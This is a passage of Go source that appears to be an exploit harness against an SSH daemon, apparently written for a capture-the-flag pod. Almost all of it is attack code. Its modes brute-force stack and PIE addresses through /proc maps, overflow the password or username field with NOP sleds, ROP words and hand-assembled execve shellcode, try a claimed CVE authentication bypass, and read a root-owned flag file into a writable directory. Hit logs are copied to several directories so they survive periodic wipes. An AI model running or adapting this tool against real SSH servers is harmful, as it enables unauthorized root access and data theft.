						body = append(body, []byte(fillerFor(pad, 8-len(hb)))...)
					}
				} else {
					body = append(body, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41)
				}
				body = append(body, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41)
				body = append(body, byte(b), byte(b>>8), byte(b>>16), byte(b>>24),
					byte(b>>32), byte(b>>40), byte(b>>48), byte(b>>56))
				body = append(body, pb...)
				u, p := user, pass
				if field == "pass" {
					p += string(body)
				} else {
					u += string(body)
				}
				methods = append(methods, ssh.Password(p))
				tried++
			}
			cfg := &ssh.ClientConfig{
				User:            user,
				Auth:            methods,
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("SURVIVOR window=%#x..%#x shell said: %q\n", first, first+int64(batch)*8, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tried, start)
	case "stackhit":
		// Stack sweep that checks for a real shell instead of only a clean
		// verdict: filler, junk over the two slots after the 64-byte buffer,
		// the candidate address in the return slot, then the sled and
		// shellcode. A candidate that answers is the one that pointed at the
		// sled, so the session channel on that connection is the child's
		// stdio and -shell runs there.
		filler := fillerFor(pad, from)
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			addr := start + int64(i)*8
			body := make([]byte, 16)
			word(body, 8, addr)
			body = append(body, raw...)
			u, p := user, pass
			if field == "pass" {
				p += filler + string(body)
			} else {
				u += filler + string(body)
			}
			cfg := &ssh.ClientConfig{
				User:            u,
				Auth:            []ssh.AuthMethod{ssh.Password(p)},
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("addr=%#x shell said: %q\n", addr, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d addresses from %#x\n", tries, start)
	case "stack":
		// Jump into the username buffer itself: filler to the end of the
		// 64-byte buffer, junk over the two slots after it, then the return
		// address pointing at -base plus i*8, then the NOP sled and
		// shellcode. Each candidate is its own connection, so the child that
		// answers tells whether that stack address held the sled.
		filler := fillerFor(pad, from)
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			addr := start + int64(i)*8
			body := make([]byte, 16)
			word(body, 8, addr)
			body = append(body, raw...)
			u, p := user, pass
			if field == "pass" {
				p += filler + string(body)
			} else {
				u += filler + string(body)
			}
			out := attempt(host, u, p, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("addr=%#x -> %s\n", addr, out)
			}
		}
		fmt.Printf("tried %d addresses from %#x\n", tries, start)
	case "pwn":
		// One attempt with the chain, then talk to the shell the chain
		// exec'd: sshd-auth's stdio is the channel, so a line written to the
		// session is a command line and its output comes back.
		filler := fillerFor(pad, from)
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            []ssh.AuthMethod{ssh.Password(pass + filler + string(raw))},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         25 * time.Second,
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("auth %s | %s\n", classify(err), firstLine(err.Error()))
			return
		}
		defer c.Close()
		sess, err := c.NewSession()
		if err != nil {
			fmt.Println("session:", err)
			return
		}
		defer sess.Close()
		w, err := sess.StdinPipe()
		if err != nil {
			fmt.Println("stdin:", err)
			return
		}
		out, err := sess.StdoutPipe()
		if err != nil {
			fmt.Println("stdout:", err)
			return
		}
		if err = sess.Shell(); err != nil {
			fmt.Println("shell:", err)
			return
		}
		if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
			fmt.Println("write:", err)
			return
		}
		buf := make([]byte, 8192)
		got := make(chan string, 1)
		go func() {
			n, _ := io.ReadAtLeast(out, buf, 1)
			got <- string(buf[:n])
		}()
		select {
		case s := <-got:
			fmt.Printf("shell said: %q\n", s)
		case <-time.After(6 * time.Second):
			fmt.Println("shell silent")
		}
	case "sweep":
		for n := from; n <= to; n += step {
			filler := fillerFor(pad, n)
			u, p := user, pass
			if field == "pass" {
				p = pass + filler
			} else {
				u = user + filler
			}
			out := attempt(host, u, p, auth)
			fmt.Printf("%-6d %s\n", n, out)
		}
	case "probe":
		fmt.Println(attempt(host, user, pass, auth))
	case "hold":
		// Block the handshake on a keyboard-interactive reply and watch /proc
		// meanwhile. The sshd-auth child serving this connection lives as long
		// as the connection does, so its first mapping gives the PIE base the
		// ROP chain needs and [stack] gives the frame the overflow reaches.
		seen := map[string]bool{}
		stop := make(chan struct{})
		go func() {
			t := time.NewTicker(30 * time.Millisecond)
			defer t.Stop()
			for {
				select {
				case <-t.C:
					dumpAuthChildren(seen)
				case <-stop:
					return
				}
			}
		}()
		method := ssh.KeyboardInteractive(func(_, _ string, qs []string, _ []bool) ([]string, error) {
			fmt.Printf("hold: callback in, %d questions\n", len(qs))
			time.Sleep(time.Duration(delayMs) * time.Millisecond)
			fmt.Println("hold: callback out")
			r := make([]string, len(qs))
			for i := range r {
				r[i] = pass
			}
			return r, nil
		})
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            []ssh.AuthMethod{method},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         30 * time.Second,
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err == nil {
			fmt.Println("hold: logind")
			c.Close()
		} else {
			fmt.Println("hold:", classify(err), firstLine(err.Error()))
		}
		close(stop)
		time.Sleep(80 * time.Millisecond)
		dumpAuthChildren(seen)
	case "spwatch":
		// Hold one connection open and read the child serving it: the syscall
		// line gives the stack pointer of the process blocked in poll/read, and
		// the maps give the region that contains it. That pins the window the
		// DES frame sits in without needing /proc/<pid>/mem. The scan runs in a
		// ticker goroutine because the pod's sshd picks password before
		// keyboard-interactive, so the callback alone would never fire.
		stop := make(chan struct{})
		go func() {
			t := time.NewTicker(150 * time.Millisecond)
			defer t.Stop()
			for {
				select {
				case <-t.C:
					scanForSp(childname, pass)
				case <-stop:
					return
				}
			}
		}()
		kbd := ssh.KeyboardInteractive(func(_, _ string, qs []string, _ []bool) ([]string, error) {
			scanForSp(childname, pass)
			time.Sleep(time.Duration(delayMs) * time.Millisecond)
			r := make([]string, len(qs))
			for i := range r {
				r[i] = pass
			}
			return r, nil
		})
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            []ssh.AuthMethod{ssh.Password(pass), kbd},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         30 * time.Second,
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Println("spwatch:", classify(err), firstLine(err.Error()))
		} else {
			// A short command keeps this connection's child alive, so the
			// ticker sees the process that served the authentication and its
			// stack still holds the DES frame's remains.
			fmt.Println("spwatch: logged in")
			if s, e := c.NewSession(); e == nil {
				s.CombinedOutput("sleep 2")
				s.Close()
			}
			c.Close()
		}
		close(stop)
		time.Sleep(200 * time.Millisecond)
		scanForSp(childname, pass)
	case "bases":
		// Sample how much the PIE base and the stack of a freshly exec'd
		// sshd-auth vary. Our own copy runs as webapp, so its maps are
		// readable while the root-owned ones are not, and the spread decides
		// whether a blind ROP sweep is feasible at all.
		for i := 0; i < tries; i++ {
			argv := strings.Fields(payload)
			c := exec.Command(argv[0], argv[1:]...)
			pw, err := c.StdinPipe()
			if err != nil {
				fmt.Println("bases pipe:", err)
				return
			}
			var out bytes.Buffer
			c.Stdout, c.Stderr = &out, &out
			if err := c.Start(); err != nil {
				fmt.Println("bases start:", err)
				return
			}
			time.Sleep(time.Duration(40+delayMs) * time.Millisecond)
			m, err := os.ReadFile("/proc/" + strconv.Itoa(c.Process.Pid) + "/maps")
			if err != nil {
				fmt.Printf("bases %d pid=%d err=%v\n", i, c.Process.Pid, err)
			} else {
				lines := strings.Split(strings.TrimRight(string(m), "\n"), "\n")
				var exe, stack string
				for _, l := range lines {
					if strings.Contains(l, "sshd") && exe == "" {
						exe = l
					}
					if strings.HasSuffix(l, "[stack]") {
						stack = l
					}
				}
				fmt.Printf("bases %d n=%d exe=%s stk=%s\n", i, len(lines), exe, stack)
				if len(lines) <= 1 {
					fmt.Printf("bases %d out=%q\n", i, firstLine(out.String()))
				}
			}
			pw.Close()
			c.Process.Kill()
			c.Wait()
		}
	case "known":
		// Start our own sshd on another port, read its mappings (our copy
		// runs as webapp, so they are readable), and sweep the return slot
		// against that known layout. The offset that survives here is the
		// frame depth to use against the real listener, where only the stack
		// top is unknown.
		argv := strings.Fields(payload)
		srv := exec.Command(argv[0], argv[1:]...)
		spw, err := srv.StdinPipe()
		if err != nil {
			fmt.Println("known pipe:", err)
			return
		}
		srv.Stdout, srv.Stderr = io.Discard, io.Discard
		if err := srv.Start(); err != nil {
			fmt.Println("known start:", err)
			return
		}
		time.Sleep(400 * time.Millisecond)
		m, err := os.ReadFile("/proc/" + strconv.Itoa(srv.Process.Pid) + "/maps")
		if err != nil {
			fmt.Println("known maps:", err)
			spw.Close()
			srv.Process.Kill()
			return
		}
		var base, top int64
		for _, l := range strings.Split(string(m), "\n") {
			f := strings.Fields(l)
			if len(f) < 2 {
				continue
			}
			lo, _ := strconv.ParseInt(strings.SplitN(f[0], "-", 2)[0], 16, 64)
			if base == 0 && strings.Contains(l, "sshd") {
				base = lo
			}
			if strings.HasSuffix(l, "[stack]") {
				hi, _ := strconv.ParseInt(strings.SplitN(f[0], "-", 2)[1], 16, 64)
				top = hi
			}
		}
		fmt.Printf("known pid=%d base=%#x stacktop=%#x\n", srv.Process.Pid, base, top)
		sled := bytes.Repeat([]byte{0xc3}, tries)
		head, err := decodeHex(hexOr(head, "0100000000000000"))
		if err != nil {
			fmt.Println("known head:", err)
			return
		}
		regs := bytes.Repeat([]byte{0x41}, 40)
		for off := int64(from); off <= int64(to); off += int64(step) {
			var body []byte
			body = append(body, sled...)
			body = append(body, head...)
			body = append(body, regs...)
			var a [8]byte
			v := top - off
			for i := 0; i < 8; i++ {
				a[i] = byte(v >> (8 * i))
			}
			body = append(body, a[:]...)
			u, p := user, pass
			if field == "pass" {
				p = pass + string(body)
			} else {
				u = user + string(body)
			}
			out := attempt(host, u, p, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("known HIT off=%d addr=%#x -> %s\n", off, v, out)
			}
		}
		fmt.Printf("known swept %#x..%#x step %d from top %#x\n", from, to, step, top)
		spw.Close()
		srv.Process.Kill()
		srv.Wait()
	case "lay":
		// Start our own sshd, block one connection on a keyboard-interactive
		// reply, and read that child's stack while it waits. The password is
		// the answer, so the overflowing bytes are already in place and their
		// address, the bytes that follow them, and the child's own PIE base
		// all become measurable instead of guessed.
		argv := strings.Fields(payload)
		srv := exec.Command(argv[0], argv[1:]...)
		spw, err := srv.StdinPipe()
		if err != nil {
			fmt.Println("lay pipe:", err)
			return
		}
		srv.Stdout, srv.Stderr = io.Discard, io.Discard
		if err := srv.Start(); err != nil {
			fmt.Println("lay start:", err)
			return
		}
		defer func() { spw.Close(); srv.Process.Kill() }()
		time.Sleep(400 * time.Millisecond)
		marker := []byte("SNZESNZ-SNZESNZ-")
		if tries > len(marker) {
			marker = bytes.Repeat(marker, tries/len(marker)+1)[:tries]
		}
		got := make(chan string, 1)
		go func() {
			// The first attempt has already reached the child by the time we
			// look, and one child serves every attempt on this connection,
			// so the bytes we sent are in place while we read them back.
			time.Sleep(500 * time.Millisecond)
			var sb strings.Builder
			if ds, err := os.ReadDir("/proc"); err == nil {
				for _, d := range ds {
					cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
					if err != nil {
						continue
					}
					if s := string(cl); strings.Contains(s, "sshd") {
						fmt.Fprintf(&sb, "[pid=%s cmd=%q] ", d.Name(),
							strings.TrimSpace(strings.ReplaceAll(s, "\x00", " ")))
					}
				}
			} else {
				fmt.Fprintf(&sb, "readdir %v", err)
			}
			for _, pid := range authChildren(srv.Process.Pid) {
				s, err := describeChild(pid, marker)
				if err != nil {
					fmt.Fprintf(&sb, "pid=%d err=%v; ", pid, err)
					continue
				}
				fmt.Fprintf(&sb, "pid=%d %s; ", pid, s)
			}
			got <- sb.String()
		}()
		auths := make([]ssh.AuthMethod, 0, 24)
		for i := 0; i < 24; i++ {
			auths = append(auths, ssh.Password(pass))
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            auths,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         8 * time.Second,
		}
		fmt.Printf("lay probing %s with %d marker bytes\n", host, len(marker))
		c, err := ssh.Dial("tcp", host, cfg)
		if err == nil {
			c.Close()
		}
		fmt.Println(<-got)
		fmt.Println("lay verdict:", classify(err))
	case "aim":
		// The measurement the ROP has been missing: aim at the child we can
		// actually see. Attempt 0 wakes the connection so sshd-auth exists,
		// attempt 1 reads that child's maps, attempts 2.. walk the return slot
		// down from that child's own stack top. A hit proves both the depth
		// and that the chain runs.
		argv := strings.Fields(payload)
		c := exec.Command(argv[0], argv[1:]...)
		var out bytes.Buffer
		c.Stdout, c.Stderr = &out, &out
		if err := c.Start(); err != nil {
			fmt.Println("aim start:", err)
			return
		}
		defer func() { c.Process.Kill(); c.Wait() }()
		time.Sleep(time.Duration(40+delayMs) * time.Millisecond)
		head, err := decodeHex(hexOr(head, "0100000000000000"))
		if err != nil {
			fmt.Println("aim head:", err)
			return
		}
		sled := bytes.Repeat([]byte{0xc3}, tries)
		body := append(sled, head...)
		body = append(body, bytes.Repeat([]byte{0x41}, 40)...)
		prefix := pass + string(body)
		var top, base int64
		var seen string
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{ssh.Password("probe")},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 20 * time.Second,
		}
		// keyboard-interactive is the only exported hook that runs between
		// attempts on one connection, so the response bytes are built after
		// the child exists and its maps have been read.
		kbd := func(n int) ssh.AuthMethod {
			return ssh.KeyboardInteractive(func(_, _ string, _ []string, _ []bool) ([]string, error) {
				if top == 0 {
					pid := newestAuthChild(c.Process.Pid)
					if pid <= 0 {
						return []string{"probe"}, nil
					}
					m, err := os.ReadFile("/proc/" + strconv.Itoa(pid) + "/maps")
					if err != nil {
						fmt.Printf("aim child=%d maps err=%v\n", pid, err)
						return []string{"probe"}, nil
					}
					for _, l := range strings.Split(string(m), "\n") {
						f := strings.Fields(l)
						if len(f) < 2 {
							continue
						}
						if strings.Contains(l, "sshd") && base == 0 {
							lo, _ := strconv.ParseInt(strings.SplitN(f[0], "-", 2)[0], 16, 64)
							base = lo
						}
						if strings.HasSuffix(l, "[stack]") {
							hi, _ := strconv.ParseInt(strings.SplitN(f[1], "-", 2)[1], 16, 64)
							top = hi
						}
					}
					seen = fmt.Sprintf("child=%d top=%#x base=%#x", pid, top, base)
					fmt.Println("aim", seen)
					if top == 0 {
						return []string{"probe"}, nil
					}
				}
				a := top - int64(from) - int64(n-1)*int64(step)
				var q [8]byte
				for i := 0; i < 8; i++ {
					q[i] = byte(a >> (8 * i))
				}
				return []string{prefix + string(q[:])}, nil
			})
		}
		for i := 1; i <= ntries; i++ {
			cfg.Auth = append(cfg.Auth, kbd(i))
		}
		var cl *ssh.Client
		var err2 error
		for attempt := 0; attempt < 20; attempt++ {
			cl, err2 = ssh.Dial("tcp", host, cfg)
			if err2 == nil || !strings.Contains(err2.Error(), "refused") {
				break
			}
			time.Sleep(100 * time.Millisecond)
		}
		err = err2
		if err != nil {
			fmt.Printf("aim verdict: %s (%s)\n", classify(err), firstLine(err.Error()))
			return
		}
		fmt.Println("aim LOGGED IN", seen)
		s, err := cl.NewSession()
		if err != nil {
			fmt.Println("aim session:", err)
			return
		}
		b, _ := s.CombinedOutput(shellcmd)
		fmt.Printf("aim shell=%q\n", string(b))
		s.Close()
		cl.Close()
	case "sshole":
		// CVE-2026-123158: sshd 10.6p1 on musl without PAM keeps a pointer
		// into libc's static getspnam() buffer across the crypt() call, so the
		// first attempt on a connection wipes the target's "*" hash and the
		// second attempt compares it as empty. Any password of 257..1024 bytes
		// then logs in, for an account whose shadow field is "*".
		lens := []int{256, 257, 300, 512, 1023, 1024, 1025, 2048}
		if ntries > 0 && tries > 0 && mode == "sshole" && from > 0 {
			lens = []int{from, to}
		}
		warm := "first-attempt-wipes-the-buffer"
		if tries > 0 {
			warm = fillerFor("B", tries)
		}
		for _, n := range lens {
			long := fillerFor(pad, n)
			tries_ := []ssh.AuthMethod{ssh.Password(warm)}
			for k := 0; k < ntries; k++ {
				tries_ = append(tries_, ssh.Password(long))
			}
			cfg := &ssh.ClientConfig{
				User:            user,
				Auth:            tries_,
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				fmt.Printf("sshole %s len=%d -> %s\n", user, n, classify(err))
				continue
			}
			s, e := c.NewSession()
			if e != nil {
				fmt.Printf("sshole %s len=%d -> LOGGED IN, session: %v\n", user, n, e)
				c.Close()
				continue
			}
			b, _ := s.CombinedOutput(shellcmd)
			fmt.Printf("sshole %s len=%d -> LOGGED IN shell=%q\n", user, n, firstLine(string(b)))
			s.Close()
			c.Close()
		}
	case "part":
		// Partial overwrite. Only the low two bytes of the saved return
		// address are replaced, so the randomised page of the caller is kept
		// and only the offset inside it is swept: 65536/stride candidates
		// instead of the whole 12 GB stack window. -from is the offset of the
		// return slot in the password, measured earlier at 1024.
		fill := fillerFor(pad, int(from))
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 20 * time.Second,
		}
		v := afrom
		conns := 0
		for v < ato {
			cfg.Auth = append(cfg.Auth, ssh.Password(fill+string([]byte{byte(v), byte(v >> 8)})))
			v += astep
			if len(cfg.Auth) < ntries && v < ato {
				continue
			}
			c, err := ssh.Dial("tcp", host, cfg)
			verdict := "logind"
			if err != nil {
				verdict = classify(err)
			} else {
				s, e := c.NewSession()
				if e != nil {
					fmt.Printf("part HIT lo=%#x session=%v\n", v-int64(len(cfg.Auth))*astep, e)
				} else {
					b, _ := s.CombinedOutput(shellcmd)
					fmt.Printf("part HIT lo=%#x shell=%q\n", v-int64(len(cfg.Auth))*astep, string(b))
					s.Close()
				}
				c.Close()
			}
			if verdict != "unable to authenticate" {
				fmt.Printf("part lo=%#x -> %s\n", v-int64(len(cfg.Auth))*astep, verdict)
			}
			cfg.Auth = cfg.Auth[:0]
			conns++
			if conns%50 == 0 {
				fmt.Printf("part at %#x (%d conns)\n", v, conns)
			}
		}
		fmt.Printf("part swept %#x..%#x step %#x at offset %d conns=%d\n", afrom, ato, astep, from, conns)
	case "exec1":
		// One-word chain. At the return, rdi still points at the password
		// buffer, so the buffer starts with "/bin/sh" and the return slot at
		// offset -from holds base+execve@plt. Only the PIE base is swept.
		tgt, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("exec1 base:", err)
			return
		}
		pre := []byte("/bin/sh\x00")
		if len(pre) > int(from) {
			fmt.Println("exec1: -from too small")
			return
		}
		prefix := string(pre) + strings.Repeat("A", int(from)-len(pre))
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 20 * time.Second,
		}
		b := afrom
		conns := 0
		for b < ato {
			w := uint64(b + tgt)
			var q [8]byte
			for i := 0; i < 8; i++ {
				q[i] = byte(w >> (8 * i))
			}
			cfg.Auth = append(cfg.Auth, ssh.Password(prefix+string(q[:])))
			b += astep
			if len(cfg.Auth) < ntries && b < ato {
				continue
			}
			c, err := ssh.Dial("tcp", host, cfg)
			verdict := "logind"
			if err != nil {
				verdict = classify(err)
			} else {
				s, e := c.NewSession()
				if e != nil {
					fmt.Printf("exec1 HIT base=%#x session=%v\n", b-int64(len(cfg.Auth))*astep, e)
				} else {
					out, _ := s.CombinedOutput(shellcmd)
					fmt.Printf("exec1 HIT base=%#x shell=%q\n", b-int64(len(cfg.Auth))*astep, string(out))
					s.Close()
				}
				c.Close()
			}
			if verdict != "unable to authenticate" {
				fmt.Printf("exec1 base=%#x -> %s\n", b-int64(len(cfg.Auth))*astep, verdict)
			}
			cfg.Auth = cfg.Auth[:0]
			conns++
			if conns%100 == 0 {
				fmt.Printf("exec1 at %#x (%d conns)\n", b, conns)
			}
		}
		fmt.Printf("exec1 swept base %#x..%#x step %#x target=%#x conns=%d\n", afrom, ato, astep, tgt, conns)
	case "solo":
		// Hold one connection open with a short warm-up, wait for the console
		// to drop this child's own PIE base into -payload (default
		// /tmp/base.txt), then overflow that same child with base+target. This
		// tests the single-word chain without sweeping the whole ASLR window.
		tgt, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("solo base:", err)
			return
		}
		baseFile := hexOr(payload, "/tmp/base.txt")
		pre := []byte("/bin/sh\x00")
		if len(pre) > int(from) {
			fmt.Println("solo: -from too small")
			return
		}
		prefix := string(pre) + strings.Repeat("A", int(from)-len(pre))
		n := 0
		waitBase := ssh.RetryableAuthMethod(ssh.PasswordCallback(func() (string, error) {
			if n++; n > 1 {
				deadline := time.Now().Add(50 * time.Second)
				for {
					b, err := os.ReadFile(baseFile)
					if err == nil {
						s := strings.TrimSpace(string(b))
						if s != "" {
							v, e := strconv.ParseInt(s, 0, 64)
							if e == nil {
								w := uint64(v) + uint64(tgt)
								var q [8]byte
								for i := 0; i < 8; i++ {
									q[i] = byte(w >> (8 * i))
								}
								return prefix + string(q[:]), nil
							}
						}
					}
					if time.Now().After(deadline) {
						return "stale", nil
					}
					time.Sleep(150 * time.Millisecond)
				}
			}
			return pass, nil
		}), 2)
		cfg := &ssh.ClientConfig{
			User: user,
			Auth: []ssh.AuthMethod{waitBase},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
				return nil
			},
			Timeout: 90 * time.Second,
		}
		fmt.Printf("solo warm user=%s file=%s\n", user, baseFile)
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("solo -> %s\n", classify(err))
			return
		}
		s, e := c.NewSession()
		if e != nil {
			fmt.Printf("solo HIT session=%v\n", e)
		} else {
			out, _ := s.CombinedOutput(shellcmd)
			fmt.Printf("solo HIT shell=%q\n", string(out))
			s.Close()
		}
		c.Close()
	case "sc":
		// Sled plus self-contained shellcode. The sshd here is one process
		// with no auth children, so the password buffer lives on the listener's
		// main stack. The password is a NOP sled followed by
		// execve("/bin/sh", {"sh","-c","cat /root/flag.txt > /app/data/fc.txt"})
		// shellcode with RIP-relative strings, and the return slot at offset
		// -from holds an absolute stack candidate: any candidate inside the
		// sled slides into the shellcode, so no PIE base or gadget is needed.
		// The redirect to /tmp/fc.txt matters: the shell's stdout is the
		// socketpair to sshd-session, so the file copy is what we can read back.
		sled := int(from)
		var sc []byte
		// Build: xor eax,eax; push rax; lea rax,[rip+cmd]; push rax;
		//        lea rax,[rip+c]; push rax; lea rax,[rip+sh]; push rax;
		//        mov rdi,rsp; mov rsi,rsp; xor rdx,rdx; mov rax,59; syscall
		sc = append(sc, 0x31, 0xc0, 0x50)
		type lea struct {
			at   int // offset of the disp32 inside sc
			off  int // offset of the string inside data
		}
		var leas []lea
		addLea := func(off int) {
			sc = append(sc, 0x48, 0x8d, 0x05, 0, 0, 0, 0)
			leas = append(leas, lea{at: len(sc) - 4, off: off})
			sc = append(sc, 0x50) // push rax
		}
		data := []byte{}
		addStr := func(s string) int {
			off := len(data)
			data = append(data, s...)
			data = append(data, 0)
			return off
		}
		offCmd := addStr("cat /root/flag.txt > /app/data/fc.txt")
		addLea(offCmd)
		offC := addStr("-c")
		addLea(offC)
		offSh := addStr("/bin/sh")
		addLea(offSh)
		sc = append(sc, 0x48, 0x89, 0xe6) // mov rsi,rsp (argv)
		// execve's first argument is the path *string*, not the argv array: rdi
		// has to point at "/bin/sh" itself, not at argv[0]. Verified locally
		// with tools/go/sctest, which maps the body and jumps into it.
		sc = append(sc, 0x48, 0x8d, 0x3d, 0, 0, 0, 0) // lea rdi,[rip+offSh]
		leas = append(leas, lea{at: len(sc) - 4, off: offSh})
		sc = append(sc, 0x48, 0x31, 0xd2) // xor rdx,rdx
		sc = append(sc, 0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x00)
		sc = append(sc, 0x0f, 0x05) // syscall
		// disp32 is relative to the end of the lea instruction, and the data
		// block starts right after the code.
		for _, l := range leas {
			disp := int32(len(sc) + l.off - (l.at + 4))
			sc[l.at] = byte(disp)
			sc[l.at+1] = byte(disp >> 8)
			sc[l.at+2] = byte(disp >> 16)
			sc[l.at+3] = byte(disp >> 24)
		}
		payload := append(append([]byte{}, sc...), data...)
		if sled <= len(payload) {
			fmt.Println("sc: -from too small")
			return
		}
		body := append(bytes.Repeat([]byte{0x90}, sled-len(payload)), payload...)
		a := afrom
		conns := 0
		hist := map[string]int{}
		survivors := []string{}
		// A hit shows up in two ways: the execed shell leaves the connection
		// open (Dial times out) or the shell exits and the link closes cleanly.
		// Log lines go to several directories because the pod wipes them
		// periodically while the sweep keeps running.
		mark := func(format string, args ...any) {
			line := fmt.Sprintf(format, args...)
			fmt.Println(line)
			for _, p := range []string{"/tmp/hits.txt", "/var/tmp/hits.txt", "/app/data/hits.txt", "/dev/shm/hits.txt", "/usr/local/share/sn/hits.txt"} {
				if f, e := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o666); e == nil {
					fmt.Fprintln(f, line)
					f.Close()
				}
			}
		}
		// One candidate costs a full TCP plus key-exchange handshake, so the
		// sweep is handshake-bound rather than CPU-bound. -workers runs that
		// many dials at once, which is what makes the 2 GiB window finish in
		// minutes instead of hours.
		type result struct {
			addr    int64
			verdict string
		}
		jobs := make(chan int64, workers*4)
		done := make(chan []result, workers)
		var wg sync.WaitGroup
		for w := 0; w < workers; w++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				var got []result
				cfg := &ssh.ClientConfig{
					User:            user,
					HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
					Timeout:         20 * time.Second,
				}
				for addr := range jobs {
					var q [8]byte
					for i := 0; i < 8; i++ {
						q[i] = byte(uint64(addr) >> (8 * i))
					}
					cfg.Auth = []ssh.AuthMethod{ssh.Password(string(body) + string(q[:]))}
					c, err := ssh.Dial("tcp", host, cfg)
					verdict := "ok"
					if err != nil {
						verdict = err.Error()
						switch {
						case strings.Contains(verdict, "timeout"):
							verdict = "timeout"
						case strings.Contains(verdict, "reset"):
							verdict = "reset"
						case strings.Contains(verdict, "EOF") || strings.Contains(verdict, "eof"):
							verdict = "eof"
						}
					} else {
						s, e := c.NewSession()
						if e != nil {
							verdict = "session:" + e.Error()
						} else {
							out, _ := s.CombinedOutput(shellcmd)
							verdict = "shell:" + string(out)
							s.Close()
						}
						c.Close()
					}
					got = append(got, result{addr, verdict})
					// Report a survivor the moment it happens: a pass is
					// twenty minutes long and the flag is worth reading
					// as soon as the shell answers.
					if verdict != "reset" && verdict != "eof" {
						mark("sc hit %#x %s", addr, verdict)
					}
					if len(got)%250 == 0 {
						fmt.Printf("sc at %#x (%d done)\n", addr, len(got))
					}
				}
				done <- got
			}()
		}
		go func() {
			for a < ato {
				jobs <- a
				a += astep
			}
			close(jobs)
		}()
		wg.Wait()
		close(done)
		for got := range done {
			for _, r := range got {
				conns++
				hist[r.verdict]++
				if r.verdict != "reset" {
					survivors = append(survivors, fmt.Sprintf("%#x:%s", r.addr, r.verdict))
				}
			}
		}
		sort.Slice(survivors, func(i, j int) bool { return survivors[i] < survivors[j] })
		for k, v := range hist {
			fmt.Printf("hist %s=%d\n", k, v)
		}
		if len(survivors) > 40 {
			mark("sc surv %s +%d more", strings.Join(survivors[:40], ","), len(survivors)-40)
